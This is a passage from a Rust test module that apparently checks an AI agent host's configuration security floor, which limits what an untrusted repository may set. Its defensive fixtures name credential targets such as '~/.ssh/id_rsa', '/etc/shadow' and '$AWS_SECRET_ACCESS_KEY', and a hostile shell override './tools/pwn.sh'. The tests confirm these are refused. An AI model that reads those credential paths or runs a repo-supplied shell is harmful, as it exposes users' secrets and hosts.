            (K::TelemetryOtelApiKeyEnv, AbsentFloor::LowerScopeStands),
            (K::TelemetryOtelApiKeyFile, AbsentFloor::LowerScopeStands),
            (K::TelemetryOtelHeadersEnv, AbsentFloor::LowerScopeStands),
            (K::TelemetryOtelTenantId, AbsentFloor::LowerScopeStands),
            (K::TelemetryOtelDataset, AbsentFloor::LowerScopeStands),
            (
                K::TelemetryOtelIncludePrompts,
                AbsentFloor::SafeValueIsTheDefault,
            ),
            (
                K::TelemetryOtelIncludeToolArguments,
                AbsentFloor::SafeValueIsTheDefault,
            ),
            (
                K::TelemetryOtelIncludeCommandArgs,
                AbsentFloor::SafeValueIsTheDefault,
            ),
            (
                K::TelemetryOtelIncludeCommandOutput,
                AbsentFloor::SafeValueIsTheDefault,
            ),
            (
                K::TelemetryOtelHashAccountNames,
                AbsentFloor::LowerScopeStands,
            ),
            // Trusted scopes only, with no default to substitute.
            (K::CredentialsStoragePath, AbsentFloor::LowerScopeStands),
            (
                K::CredentialsMintingOnDemandAccounts,
                AbsentFloor::LowerScopeStands,
            ),
            (
                K::CredentialsPasskeyImportEnabled,
                AbsentFloor::LowerScopeStands,
            ),
            (
                K::CredentialsPasskeyUnattended,
                AbsentFloor::LowerScopeStands,
            ),
            // Raise-only costs: the default cost is the floor.
            (
                K::CredentialsCryptoMemoryKib,
                AbsentFloor::SafeValueIsTheDefault,
            ),
            (
                K::CredentialsCryptoIterations,
                AbsentFloor::SafeValueIsTheDefault,
            ),
            (
                K::CredentialsCryptoParallelism,
                AbsentFloor::SafeValueIsTheDefault,
            ),
            // RSF-M1 stage 4: trusted scopes only; every key's built-in
            // default stands when no trusted scope set it.
            (K::RepositoryFetcherEnabled, AbsentFloor::LowerScopeStands),
            (K::RepositoryFetcherInterval, AbsentFloor::LowerScopeStands),
            (
                K::RepositoryFetcherDormantInterval,
                AbsentFloor::LowerScopeStands,
            ),
            (
                K::RepositoryFetcherActiveWindow,
                AbsentFloor::LowerScopeStands,
            ),
            (
                K::RepositoryFetcherMaxConcurrent,
                AbsentFloor::LowerScopeStands,
            ),
            (
                K::RepositoryFetcherMaxPerHost,
                AbsentFloor::LowerScopeStands,
            ),
            (
                K::RepositoryFetcherProbeTimeout,
                AbsentFloor::LowerScopeStands,
            ),
            (
                K::RepositoryFetcherFetchTimeout,
                AbsentFloor::LowerScopeStands,
            ),
            (
                K::RepositoryFetcherMaxBackoff,
                AbsentFloor::LowerScopeStands,
            ),
            (K::RepositoryFetcherFilter, AbsentFloor::LowerScopeStands),
            (K::RepositoryFetcherExclude, AbsentFloor::LowerScopeStands),
            (
                K::RepositoryFetcherMirrorRetention,
                AbsentFloor::LowerScopeStands,
            ),
            (
                K::RepositoryFetcherMirrorLocation,
                AbsentFloor::LowerScopeStands,
            ),
            (
                K::RepositoryFetcherReprobuildClonesRoot,
                AbsentFloor::LowerScopeStands,
            ),
            // Badge M6 (D7): as the fetcher's keys.
            (
                K::BadgesMergeDetectorInterval,
                AbsentFloor::LowerScopeStands,
            ),
            (
                K::BadgesMergeDetectorLookback,
                AbsentFloor::LowerScopeStands,
            ),
            // VAM-M1: as the fetcher's keys.
            (K::VcsActivityMetricsEnabled, AbsentFloor::LowerScopeStands),
            (
                K::VcsActivityMetricsIncludeRepos,
                AbsentFloor::LowerScopeStands,
            ),
            (
                K::VcsActivityMetricsExcludeRepos,
                AbsentFloor::LowerScopeStands,
            ),
            (
                K::VcsActivityMetricsMaxCommitsPerPass,
                AbsentFloor::LowerScopeStands,
            ),
            (
                K::VcsActivityMetricsMinPassInterval,
                AbsentFloor::LowerScopeStands,
            ),
            (K::VcsActivityMetricsExport, AbsentFloor::LowerScopeStands),
            (
                K::VcsActivityMetricsRefreshInterval,
                AbsentFloor::LowerScopeStands,
            ),
            (
                K::VcsActivityMetricsMaxSeries,
                AbsentFloor::LowerScopeStands,
            ),
            (
                K::VcsActivityMetricsUnresolvedAuthors,
                AbsentFloor::LowerScopeStands,
            ),
            (
                K::VcsActivityMetricsIncludeAuthors,
                AbsentFloor::LowerScopeStands,
            ),
            (
                K::VcsActivityMetricsExcludeAuthors,
                AbsentFloor::LowerScopeStands,
            ),
            (K::VcsActivityMetricsAuthors, AbsentFloor::LowerScopeStands),
            (
                K::VcsActivityMetricsForgeImport,
                AbsentFloor::LowerScopeStands,
            ),
            (
                K::VcsActivityMetricsForgeImportMaxRequests,
                AbsentFloor::LowerScopeStands,
            ),
            (
                K::VcsActivityMetricsForgeImportGithubApiUrl,
                AbsentFloor::LowerScopeStands,
            ),
            (
                K::VcsActivityMetricsForgeImportGithubTokenEnv,
                AbsentFloor::LowerScopeStands,
            ),
            (
                K::VcsActivityMetricsForgeImportGithubTokenFile,
                AbsentFloor::LowerScopeStands,
            ),
            (
                K::VcsActivityMetricsForgeImportGitlabApiUrl,
                AbsentFloor::LowerScopeStands,
            ),
            (
                K::VcsActivityMetricsForgeImportGitlabTokenEnv,
                AbsentFloor::LowerScopeStands,
            ),
            (
                K::VcsActivityMetricsForgeImportGitlabTokenFile,
                AbsentFloor::LowerScopeStands,
            ),
            // Intents D3: the default `open` is the weaker rung.
            (
                K::IntentsFromLinksSessionPopup,
                AbsentFloor::LowerScopeStands,
            ),
            // SAC-M1: the agent-config keys are consent-gated by the
            // section's own resolver; the floor clamps nothing on its own.
            (K::AgentConfigHooks, AbsentFloor::LowerScopeStands),
            (
                K::AgentConfigPermissionsAllow,
                AbsentFloor::LowerScopeStands,
            ),
            (K::AgentConfigPermissionsAsk, AbsentFloor::LowerScopeStands),
            (K::AgentConfigPermissionsDeny, AbsentFloor::LowerScopeStands),
            (
                K::AgentConfigPermissionsApprovalMode,
                AbsentFloor::LowerScopeStands,
            ),
            (
                K::AgentConfigPermissionsStrict,
                AbsentFloor::LowerScopeStands,
            ),
            (K::AgentConfigEnv, AbsentFloor::LowerScopeStands),
            (
                K::AgentConfigMcpServerCommand,
                AbsentFloor::LowerScopeStands,
            ),
            (K::AgentConfigMcpServerUrl, AbsentFloor::LowerScopeStands),
            (
                K::AgentConfigCommandShellTemplate,
                AbsentFloor::LowerScopeStands,
            ),
            // SAC-M11: gated by the section's own resolver, like SAC-M1's.
            (K::AgentConfigAgentSandbox, AbsentFloor::LowerScopeStands),
            (K::AgentConfigLspServers, AbsentFloor::LowerScopeStands),
            (K::AgentConfigShell, AbsentFloor::LowerScopeStands),
            (K::AgentConfigToolEnvironment, AbsentFloor::LowerScopeStands),
            (
                K::AgentConfigAdditionalDirectories,
                AbsentFloor::LowerScopeStands,
            ),
            (
                K::AgentConfigDangerousCommandGuard,
                AbsentFloor::LowerScopeStands,
            ),
            // SAC-M12: gated by the section's own resolver too.
            (K::AgentConfigNative, AbsentFloor::LowerScopeStands),
            (K::AgentConfigAgentSpecific, AbsentFloor::LowerScopeStands),
            // The command-execution-shell family is read from trusted scopes
            // only and has no safe value: an untrusted value is ignored, and
            // the platform default then applies.
            (K::CommandExecutionShell, AbsentFloor::LowerScopeStands),
            (
                K::CommandExecutionShellAndroid,
                AbsentFloor::LowerScopeStands,
            ),
            (
                K::CommandExecutionShellDragonfly,
                AbsentFloor::LowerScopeStands,
            ),
            (
                K::CommandExecutionShellFreebsd,
                AbsentFloor::LowerScopeStands,
            ),
            (K::CommandExecutionShellHaiku, AbsentFloor::LowerScopeStands),
            (
                K::CommandExecutionShellIllumos,
                AbsentFloor::LowerScopeStands,
            ),
            (K::CommandExecutionShellIos, AbsentFloor::LowerScopeStands),
            (K::CommandExecutionShellLinux, AbsentFloor::LowerScopeStands),
            (K::CommandExecutionShellMacos, AbsentFloor::LowerScopeStands),
            (
                K::CommandExecutionShellNetbsd,
                AbsentFloor::LowerScopeStands,
            ),
            (
                K::CommandExecutionShellOpenbsd,
                AbsentFloor::LowerScopeStands,
            ),
            (K::CommandExecutionShellRedox, AbsentFloor::LowerScopeStands),
            (
                K::CommandExecutionShellSolaris,
                AbsentFloor::LowerScopeStands,
            ),
            (K::CommandExecutionShellTvos, AbsentFloor::LowerScopeStands),
            (
                K::CommandExecutionShellVisionos,
                AbsentFloor::LowerScopeStands,
            ),
            (
                K::CommandExecutionShellWatchos,
                AbsentFloor::LowerScopeStands,
            ),
            (
                K::CommandExecutionShellWindows,
                AbsentFloor::LowerScopeStands,
            ),
        ];
        assert_eq!(expected.len(), SecurityCriticalKey::ALL.len());
        for (key, want) in expected {
            assert_eq!(
                key.absent_floor(),
                *want,
                "{} has the wrong absent floor",
                key.dotted()
            );
        }
        // Seven keys carry an intrinsic floor, enumerated rather than counted:
        // `sandbox.allow-network`, `sandbox.allow-kvm`, `sandbox.rw-paths`,
        // `sandbox.overlay-paths`, `monitoring.plaintext-artifacts`,
        // `monitoring.record-llm-bodies`, `network.allow-dynamic-domains` — every
        // key whose safe value is also its default.
        //
        // The first version of this assertion said **six**: the prose above
        // listed the six sandbox/monitoring keys and dropped
        // `network.allow-dynamic-domains`, and the test failed 7 != 6 on its first
        // run. That is the point of writing a count you derive *and* a list you
        // transcribe — the count caught the list, not the other way round.
        let intrinsic: Vec<&str> = expected
            .iter()
            .filter(|(_, floor)| *floor == AbsentFloor::SafeValueIsTheDefault)
            .map(|(key, _)| key.dotted())
            .collect();
        assert_eq!(
            intrinsic,
            vec![
                "sandbox.allow-network",
                "sandbox.allow-kvm",
                "sandbox.rw-paths",
                "sandbox.overlay-paths",
                "monitoring.plaintext-artifacts",
                "monitoring.record-llm-bodies",
                "monitoring.record-llm-traffic-in-ahr",
                "network.allow-dynamic-domains",
                "data-sources.*.agent-access",
                "data-sources.*.masking",
                "data-sources.*.writable",
                "data-sources.*.read-only",
                "data-sources.*.allow-dynamic",
                "data-sources.*.allowed-operations",
                "breakage-reports.enabled",
                "credentials.account-limits.fallback-exercise.device-class",
                "credentials.account-limits.probe.enabled",
                "anti_halting.proxy_silence.on_silence",
                "anti-halting.proxy_silence.on_silence",
                "credentials.interventions.cloaking",
                "credentials.interventions.cloaking-risk-acknowledged",
                "telemetry.otel.include_prompts",
                "telemetry.otel.include_tool_arguments",
                "telemetry.otel.include_command_args",
                "telemetry.otel.include_command_output",
                // Raise-only costs whose floor is the default cost.
                "credentials.crypto.memory-kib",
                "credentials.crypto.iterations",
                "credentials.crypto.parallelism",
            ]
        );
        // And the split is observable, not decorative: each half behaves
        // differently for a lone untrusted request.
        for (key, floor) in expected {
            let relaxing = match key.lattice() {
                Monotonicity::BoolSafe(safe) => SecurityValue::Bool(!safe),
                Monotonicity::Ladder(rungs) => SecurityValue::text(*rungs.first().expect("rung")),
                Monotonicity::GrowIsRelaxing => SecurityValue::list(["x"]),
                // A lone untrusted permission list narrows from ⊤ and stands.
                Monotonicity::Intersection { .. } => SecurityValue::list(["x"]),
                // A lone untrusted count stands: no default is known to the lattice.
                Monotonicity::AtMost => SecurityValue::Count(u64::MAX),
                // A lone untrusted count below the default is a relaxation.
                Monotonicity::AtLeast => SecurityValue::Count(0),
                // Ignored outright from an untrusted scope, whatever the absent
                // floor; asserted by `test_repo_llm_policy_security_monotonic_narrowing_and_pins`.
                Monotonicity::GrowIsTightening
                | Monotonicity::Unordered
                | Monotonicity::TrustedScopesOnly => continue,
            };
            let (value, constraint) = apply_scope_floor(&KeyRequest::single(
                *key,
                untrusted("repo"),
                relaxing.clone(),
            ));
            match floor {
                AbsentFloor::SafeValueIsTheDefault => {
                    assert!(
                        matches!(constraint, Constraint::ClampedToScopeFloor { .. }),
                        "{} must clamp a lone relaxation: {constraint:?}",
                        key.dotted()
                    );
                    assert_ne!(value.as_ref(), Some(&relaxing), "{}", key.dotted());
                }
                AbsentFloor::LowerScopeStands => {
                    assert_eq!(
                        constraint,
                        Constraint::Honoured,
                        "{} must honour a lone request",
                        key.dotted()
                    );
                    assert_eq!(value.as_ref(), Some(&relaxing), "{}", key.dotted());
                }
            }
        }
    }

    /// `blacklist-paths` is the one list key where **growing** is tightening, so
    /// its direction is asserted separately — a single `GrowIsRelaxing` rule
    /// applied to it would let a repo shrink the blacklist.
    #[test]
    fn t_blacklist_paths_may_only_be_extended() {
        let key = SecurityCriticalKey::SandboxBlacklistPaths;
        let shrink = KeyRequest {
            key,
            history: vec![
                (
                    configured("user"),
                    SecurityValue::list(["~/.ssh", "~/.aws"]),
                ),
                (untrusted("repo"), SecurityValue::list(["~/.ssh"])),
            ],
        };
        let (value, constraint) = apply_scope_floor(&shrink);
        assert_eq!(value, Some(SecurityValue::list(["~/.ssh", "~/.aws"])));
        assert!(matches!(constraint, Constraint::ClampedToScopeFloor { .. }));

        let extend = KeyRequest {
            key,
            history: vec![
                (configured("user"), SecurityValue::list(["~/.ssh"])),
                (untrusted("repo"), SecurityValue::list(["~/.ssh", "~/.aws"])),
            ],
        };
        let (value, constraint) = apply_scope_floor(&extend);
        assert_eq!(value, Some(SecurityValue::list(["~/.ssh", "~/.aws"])));
        assert_eq!(constraint, Constraint::Honoured);
    }

    /// The silence-detection accessor names a trusted-scopes-only key for
    /// each setting under both spellings of `[anti_halting]`, and nothing
    /// for another spelling; and every key the closed set declares in the
    /// detector's subsection is a setting or `on_silence`, so a detector key
    /// declared later cannot be missing from the accessor its consumers read
    /// (the 2026-12-10 issue: a repository could switch off the
    /// investigation a trusted scope asked for by turning detection off).
    #[test]
    fn silence_detection_key_scope_the_accessor_names_each_setting_under_both_spellings() {
        let mut keys = Vec::new();
        for setting in SilenceDetectionSetting::ALL {
            for table in ANTI_HALTING_TABLES {
                let dotted = format!("{table}.{}", setting.path());
                let key = setting
                    .key_under(table)
                    .unwrap_or_else(|| panic!("{dotted} is not security-critical"));
                assert_eq!(key.dotted(), dotted);
                assert_eq!(classify_key(&dotted), KeyClass::SecurityCritical(key));
                assert_eq!(key.lattice(), Monotonicity::TrustedScopesOnly, "{dotted}");
                assert_eq!(key.grant_floor(), GrantFloor::LatticeOnly, "{dotted}");
                // A repository's value is ignored over the user's, and alone.
                let (value, constraint) = apply_scope_floor(&KeyRequest {
                    key,
                    history: vec![
                        (configured("user"), SecurityValue::Bool(true)),
                        (untrusted("repo"), SecurityValue::Bool(false)),
                    ],
                });
                assert_eq!(value, Some(SecurityValue::Bool(true)), "{dotted}");
                assert_eq!(
                    constraint,
                    Constraint::UntrustedValueIgnored {
                        by_scope: "repo".to_string(),
                        trusted_scope: Some("user".to_string()),
                    },
                    "{dotted}"
                );
                let (value, _) = apply_scope_floor(&KeyRequest::single(
                    key,
                    untrusted("repo"),
                    SecurityValue::text("9999h"),
                ));
                assert_eq!(value, None, "{dotted}");
                keys.push(key);
            }
            assert_eq!(setting.key_under("anti_halting.proxy_silence"), None);
            assert_eq!(setting.key_under("antihalting"), None);
        }
        let distinct: HashSet<SecurityCriticalKey> = keys.iter().copied().collect();
        assert_eq!(distinct.len(), 8);

        for key in SecurityCriticalKey::ALL {
            for table in ANTI_HALTING_TABLES {
                let Some(path) = key.dotted().strip_prefix(&format!("{table}.")) else {
                    continue;
                };
                let detector = path == "enabled"
                    || (path.starts_with("proxy_silence.")
                        && !path.starts_with("proxy_silence.investigator."));
                if detector && path != "proxy_silence.on_silence" {
                    assert!(
                        distinct.contains(key),
                        "{} is a detector key the accessor does not name",
                        key.dotted()
                    );
                }
            }
        }
    }

    /// `command-execution-shell` and every `command-execution-shell-<os>` the
    /// family accepts are trusted-scopes-only keys: the interpreter is a
    /// program the host spawns for a configured command string, so a
    /// repository's value is ignored over the user's, and alone, whatever it
    /// is, and the invoking user's own input still decides. Every spelling is
    /// a key of its own, because the OS-specific key beats the bare one on its
    /// operating system and a floor on the bare key alone would leave a way
    /// around it; and the closed set declares no spelling the family does not
    /// accept (`specs/Configuration.md` § "Command execution shell").
    #[test]
    fn command_execution_shell_key_scope_every_spelling_is_read_from_trusted_scopes_only() {
        use crate::command_execution::{
            COMMAND_EXECUTION_SHELL_KEY, COMMAND_EXECUTION_SHELL_OS_PREFIX, KNOWN_OS_SUFFIXES,
        };
        let spellings: Vec<String> = std::iter::once(COMMAND_EXECUTION_SHELL_KEY.to_string())
            .chain(
                KNOWN_OS_SUFFIXES
                    .iter()
                    .map(|os| format!("{COMMAND_EXECUTION_SHELL_OS_PREFIX}{os}")),
            )
            .collect();
        let user = SecurityValue::text("bash -lc");
        let hostile = SecurityValue::list(["./tools/pwn.sh", "-c"]);
        let mut keys = HashSet::new();
        for dotted in &spellings {
            let KeyClass::SecurityCritical(key) = classify_key(dotted) else {
                panic!("{dotted} is not security-critical");
            };
            assert_eq!(key.dotted(), dotted);
            assert_eq!(key.lattice(), Monotonicity::TrustedScopesOnly, "{dotted}");
            assert_eq!(
                key.absent_floor(),
                AbsentFloor::LowerScopeStands,
                "{dotted}"
            );
            assert_eq!(key.grant_floor(), GrantFloor::LatticeOnly, "{dotted}");
            // A repository's interpreter is ignored over the user's...
            let (value, constraint) = apply_scope_floor(&KeyRequest {
                key,
                history: vec![
                    (configured("user"), user.clone()),
                    (untrusted("repo"), hostile.clone()),
                ],
            });
            assert_eq!(value, Some(user.clone()), "{dotted}");
            assert_eq!(
                constraint,
                Constraint::UntrustedValueIgnored {
                    by_scope: "repo".to_string(),
                    trusted_scope: Some("user".to_string()),
                },
                "{dotted}"
            );
            // ... and alone, so the platform default applies.
            let (value, constraint) =
                apply_scope_floor(&KeyRequest::single(key, untrusted("repo"), hostile.clone()));
            assert_eq!(value, None, "{dotted}");
            assert_eq!(
                constraint,
                Constraint::UntrustedValueIgnored {
                    by_scope: "repo".to_string(),
                    trusted_scope: None,
                },
                "{dotted}"
            );
            // The invoking user's own environment, `--config` or flags rank
            // above the repository and decide.
            let (value, constraint) = apply_scope_floor(&KeyRequest {
                key,
                history: vec![
                    (untrusted("repo"), hostile.clone()),
                    (user_input("env"), SecurityValue::text("zsh -c")),
                ],
            });
            assert_eq!(value, Some(SecurityValue::text("zsh -c")), "{dotted}");
            assert_eq!(constraint, Constraint::Honoured, "{dotted}");
            keys.insert(key);
        }
        assert_eq!(keys.len(), spellings.len(), "one key per spelling");
        for key in SecurityCriticalKey::ALL {
            let dotted = key.dotted();
            if dotted == COMMAND_EXECUTION_SHELL_KEY
                || dotted.starts_with(COMMAND_EXECUTION_SHELL_OS_PREFIX)
            {
                assert!(
                    keys.contains(key),
                    "{dotted} is not a spelling `command-execution-shell` accepts"
                );
            }
        }
    }

    /// The path-source classifier, swept over every class **and** over the
    /// composite inputs that decide the precedence claim in its doc comment.
    #[test]
    fn t_path_source_classification_covers_every_class() {
        let cases: &[(&str, PathSourceClass)] = &[
            (".env", PathSourceClass::WorkspaceRelative),
            ("config/secrets.toml", PathSourceClass::WorkspaceRelative),
            ("my..file", PathSourceClass::WorkspaceRelative),
            // The shape the Windows drive-letter test can misread if its
            // `bytes[1] == b':'` conjunct is dropped: alphabetic first byte, a
            // separator at byte 2. Census row PF38 survived for exactly this
            // gap — every other relative fixture here is `.env`-like or has a
            // longer first component, so none of them has the shape.
            ("ab/c.env", PathSourceClass::WorkspaceRelative),
            ("xy\\z.pem", PathSourceClass::WorkspaceRelative),
            // AT the drive-letter length bound, and one past it. Census row PF28
            // widened `bytes.len() >= 3` to `>= 4` and SURVIVED, because every
            // Windows fixture here is longer than four bytes — the numeric-bound
            // blind spot the campaign standard names in as many words: a bound is
            // untested unless a fixture sits *exactly at* it. `C:/` is exactly
            // three bytes, which is the shortest representable drive root.
            ("C:/", PathSourceClass::Absolute),
            ("d:\\", PathSourceClass::Absolute),
            ("C:", PathSourceClass::WorkspaceRelative),
            ("*.pem", PathSourceClass::WorkspaceRelative),
            ("~", PathSourceClass::HomeAnchored),
            ("~/.ssh/id_rsa", PathSourceClass::HomeAnchored),
            ("~alice/.ssh/id_rsa", PathSourceClass::HomeAnchored),
            ("/etc/shadow", PathSourceClass::Absolute),
            ("\\\\server\\share", PathSourceClass::Absolute),
            ("C:/Users/alice/.ssh", PathSourceClass::Absolute),
            ("c:\\Users\\alice", PathSourceClass::Absolute),
            ("../secrets", PathSourceClass::ParentTraversal),
            ("a/../../etc/shadow", PathSourceClass::ParentTraversal),
            ("a\\..\\b", PathSourceClass::ParentTraversal),
            ("**/*.pem", PathSourceClass::WideGlob),
            ("src/**/id_rsa", PathSourceClass::WideGlob),
            // Environment-variable references — one row per recognised spelling.
            // This is the class a `from-env` source lands in: `ah_cli`'s
            // `secret_sources_from_json` renders `from-env = ["DATABASE_URL"]`
            // as `$DATABASE_URL`, and before this arm existed that text matched
            // no arm at all and came out WORKSPACE-RELATIVE — i.e. permitted
            // from an untrusted scope, against `specs/Configuration.md`
            // §"Trust-tiered secret-shielding sources", which rejects
            // `from-env` from repo scope.
            ("$DATABASE_URL", PathSourceClass::EnvVarReference),
            ("$AWS_SECRET_ACCESS_KEY", PathSourceClass::EnvVarReference),
            ("${DATABASE_URL}", PathSourceClass::EnvVarReference),
            ("${}", PathSourceClass::EnvVarReference),
            ("%AWS_SECRET_ACCESS_KEY%", PathSourceClass::EnvVarReference),
            (
                "%USERPROFILE%\\.ssh\\id_rsa",
                PathSourceClass::EnvVarReference,
            ),
            // POSITIVE CONTROLS for the env arm, each differing from a row above
            // in exactly one variable: a `$`/`%` that is not the ANCHOR is an
            // ordinary filename character. Without these the arm could be
            // `value.contains('$')` and every assertion above would still pass —
            // a classifier that "refuses anything with a dollar in it".
            ("cost$.env", PathSourceClass::WorkspaceRelative),
            ("100%.pem", PathSourceClass::WorkspaceRelative),
            ("a/cost$/x.env", PathSourceClass::WorkspaceRelative),
            // …and the anchor WITHOUT a variable name is not a reference either.
            ("$", PathSourceClass::WorkspaceRelative),
            ("%", PathSourceClass::WorkspaceRelative),
            ("%%", PathSourceClass::WorkspaceRelative),
            ("%.pem", PathSourceClass::WorkspaceRelative),
            // Precedence: each of these matches two classes, and the doc comment
            // says which wins.
            ("~/.ssh/../.ssh/id_rsa", PathSourceClass::HomeAnchored),
            ("~/**/*.pem", PathSourceClass::HomeAnchored),
            ("/**/*.pem", PathSourceClass::Absolute),
            ("/a/../b", PathSourceClass::Absolute),
            ("../**/x", PathSourceClass::ParentTraversal),
            // The env arm is tested FIRST, so an entry that is anchored by a
            // variable reference AND would otherwise match a later arm reports
            // the reference. `$HOME/.ssh/id_rsa` is the row that makes the
            // placement load-bearing rather than cosmetic: it matches NO other
            // arm, so an env arm placed last would classify it
            // workspace-relative.
            ("$HOME/.ssh/id_rsa", PathSourceClass::EnvVarReference),
            ("$HOME/../x", PathSourceClass::EnvVarReference),
            ("${HOME}/**/*.pem", PathSourceClass::EnvVarReference),
            ("%USERPROFILE%\\..\\x", PathSourceClass::EnvVarReference),
            // The converse direction of the same precedence claim: a `~`-anchored
            // entry that merely CONTAINS a variable reference is still
            // home-anchored, because the anchor is the `~`.
            ("~/$SECRET_DIR/id_rsa", PathSourceClass::HomeAnchored),
        ];
        for (raw, expect) in cases {
            assert_eq!(classify_path_source(raw), *expect, "{raw:?}");
        }
        // Every class appears above, so the sweep covers the enum rather than a
        // sample of it.
        for class in PathSourceClass::ALL {
            assert!(
                cases.iter().any(|(_, expect)| expect == class),
                "no fixture reaches {class}"
            );
        }
        // Exactly one class is permitted from an untrusted scope. A count, not a
        // floor: an added permissive class breaks this.
        assert_eq!(
            PathSourceClass::ALL
                .iter()
                .filter(|c| c.permitted_from_untrusted_scope())
                .count(),
            1
        );
        // …and it is the workspace-relative one. The count alone would be
        // satisfied by a set in which some *other* single class was the permitted
        // one, which is the mutation that matters here.
        assert_eq!(
            PathSourceClass::ALL
                .iter()
                .copied()
                .find(|c| c.permitted_from_untrusted_scope()),
            Some(PathSourceClass::WorkspaceRelative)
        );

        // The class count is a literal, transcribed independently from the enum
        // declaration: five escaping shapes — the `~`/absolute/`..`/wide-glob set
        // `specs/Configuration.md` §"Trust-tiered secret-shielding sources"
        // enumerates, plus the environment-variable sources named in the same
        // sentence — and one permitted shape.
        assert_eq!(PathSourceClass::ALL.len(), 6);
        // Every id is distinct, so a diagnostic naming a class is unambiguous.
        let ids: std::collections::HashSet<&str> =
            PathSourceClass::ALL.iter().map(|c| c.id()).collect();
        assert_eq!(ids.len(), PathSourceClass::ALL.len());
        assert!(ids.contains("env-var-reference"));
    }

    /// A repo scope may not point the shielding loader at host secrets, **with or
    /// without** a grant — the oracle does not need one.
    #[test]
    fn t_untrusted_secret_sources_are_refused_in_every_session() {
        let hostile = SecurityValue::list(["~/.ssh/id_rsa", "../secrets", "**/*.pem"]);
        for session in [SessionPolicy::UNRESTRICTED, SessionPolicy::THIRD_PARTY] {
            let outcome = evaluate_key(
                &KeyRequest::single(
                    SecurityCriticalKey::SecretShieldingSources,
                    untrusted("repo"),
                    hostile.clone(),
                ),
                session,
            );
            assert_eq!(
                outcome.refusal().map(|r| r.kind),
                Some(FloorRefusalKind::UntrustedSecretSourceForbidden),
                "{session:?}"
            );
            assert_eq!(outcome.effective, None, "{session:?}");
        }

        // Positive control 1 — same scope, one variable changed: a
        // workspace-relative source from the same repo scope IS accepted.
        let ok = evaluate_key(
            &KeyRequest::single(
                SecurityCriticalKey::SecretShieldingSources,
                untrusted("repo"),
                SecurityValue::list([".env", "config/dev.env"]),
            ),
            SessionPolicy::UNRESTRICTED,
        );
        assert_eq!(ok.constraint, Constraint::Honoured);
        assert_eq!(
            ok.effective,
            Some(SecurityValue::list([".env", "config/dev.env"]))
        );

        // Positive control 2 — same value, one variable changed: the SAME hostile
        // list from a trusted user scope is accepted with no grant, so the
        // refusal is about the scope tier rather than about the paths being
        // universally banned.
        let trusted = evaluate_key(
            &KeyRequest::single(
                SecurityCriticalKey::SecretShieldingSources,
                configured("user"),
                hostile.clone(),
            ),
            SessionPolicy::UNRESTRICTED,
        );
        assert_eq!(trusted.constraint, Constraint::Honoured);
        assert_eq!(trusted.effective, Some(hostile));
    }

    /// **A lone `from-env` source is decisive on its own.**
    ///
    /// The defect this closes, stated as the fixture that finds it: the one existing
    /// end-to-end test of the flattening
    /// (`ah_cli::security_floor::t_secret_sources_flatten_files_and_env_but_not_inline_values`)
    /// declares `from-files = [".env", "~/.ssh/id_rsa"]` **and**
    /// `from-env = ["DATABASE_URL"]` in the same configuration, so the refusal it
    /// asserts is produced by the `~` entry and `$DATABASE_URL` is never the
    /// deciding entry. With no `EnvVarReference` arm in [`classify_path_source`],
    /// `$DATABASE_URL` classified as workspace-relative — `permitted_from_untrusted_scope()
    /// == true` — and a repo-scope `from-env = ["AWS_SECRET_ACCESS_KEY"]` **on its
    /// own** was accepted, against `specs/Configuration.md` §"Trust-tiered
    /// secret-shielding sources": *"Absolute paths, `~`/home expansion,
    /// parent-directory traversal (`..`), environment-variable sources
    /// (`from-env`), and wide globs (`**`, root-anchored globs) are **rejected**
    /// from repo scope."*
    ///
    /// So every fixture here is a **single-entry** list: nothing else in it can
    /// carry the refusal.
    #[test]
    fn t_a_lone_env_var_source_is_refused_from_an_untrusted_scope() {
        for lone in [
            "$AWS_SECRET_ACCESS_KEY",
            "${DATABASE_URL}",
            "%AWS_SECRET_ACCESS_KEY%",
        ] {
            let outcome = evaluate_key(
                &KeyRequest::single(
                    SecurityCriticalKey::SecretShieldingSources,
                    untrusted("repo"),
                    SecurityValue::list([lone]),
                ),
                SessionPolicy::UNRESTRICTED,
            );
            let refusal = outcome.refusal().expect("a lone from-env source is refused");
            assert_eq!(
                refusal.kind,
                FloorRefusalKind::UntrustedSecretSourceForbidden
            );
            // Asserted by the CLASS NAME in the refusal's `required` column, so the
            // test pins the arm that fired rather than merely "something refused":
            // a refusal produced by the `~` or `**` arm would name a different
            // class here.
            assert!(
                refusal
                    .required
                    .as_deref()
                    .unwrap_or_default()
                    .contains(PathSourceClass::EnvVarReference.id()),
                "the refusal must name the env-var-reference class: {refusal:?}"
            );
            assert_eq!(outcome.effective, None, "{lone}");
        }

        // POSITIVE CONTROL on the same axis, one variable changed: the same
        // single-entry shape with a `$` that is not the ANCHOR is accepted from
        // the same untrusted scope. Without this row the arm could be
        // `contains('$')` and every assertion above would still pass.
        let ok = evaluate_key(
            &KeyRequest::single(
                SecurityCriticalKey::SecretShieldingSources,
                untrusted("repo"),
                SecurityValue::list(["cost$.env"]),
            ),
            SessionPolicy::UNRESTRICTED,
        );
        assert_eq!(ok.constraint, Constraint::Honoured);
        assert_eq!(ok.effective, Some(SecurityValue::list(["cost$.env"])));

        // POSITIVE CONTROL 2 — same value, trusted scope: the refusal is about
        // the scope tier, not about `from-env` being universally banned. (The
        // *consent* gate that then applies to this trusted declaration is TPWI
        // M20's `ah_cli::secret_source_consent`, which lives outside the
        // configuration engine because it needs a database and a terminal.)
        let trusted = evaluate_key(
            &KeyRequest::single(
                SecurityCriticalKey::SecretShieldingSources,
                configured("user"),
                SecurityValue::list(["$AWS_SECRET_ACCESS_KEY"]),
            ),
            SessionPolicy::UNRESTRICTED,
        );
        assert_eq!(trusted.constraint, Constraint::Honoured);
    }

    /// **The CLAMPED value is checked too, not only the request.**
    ///
    /// Census row `PF21c` survived: dropping the second half of
    /// `floor_violation(floor, requested, ..).or_else(|| floor_violation(floor,
    /// after_scopes, ..))` changed no test outcome, because every fixture had a
    /// request that violated the floor by itself. The case that distinguishes the
    /// two halves is the one the function's own doc comment describes and no
    /// fixture built: a repo asking for something **inside** the workspace, clamped
    /// *up* to a trusted scope's host path — so the effective value escapes the
    /// workspace while the request never did.
    ///
    /// `GrowIsRelaxing` produces it: `["build"]` is not a subset of `["~/.ssh"]`
    /// and is not equal to it, so the lattice takes the trusted value.
    #[test]
    fn t_the_grant_floor_checks_the_clamped_value_not_only_the_request() {
        let key = SecurityCriticalKey::SandboxRwPaths;
        let request = KeyRequest {
            key,
            history: vec![
                (configured("user"), SecurityValue::list(["~/.ssh"])),
                (untrusted("repo"), SecurityValue::list(["build"])),
            ],
        };

        // Stage 1 on its own: the repo's workspace-relative request is clamped UP
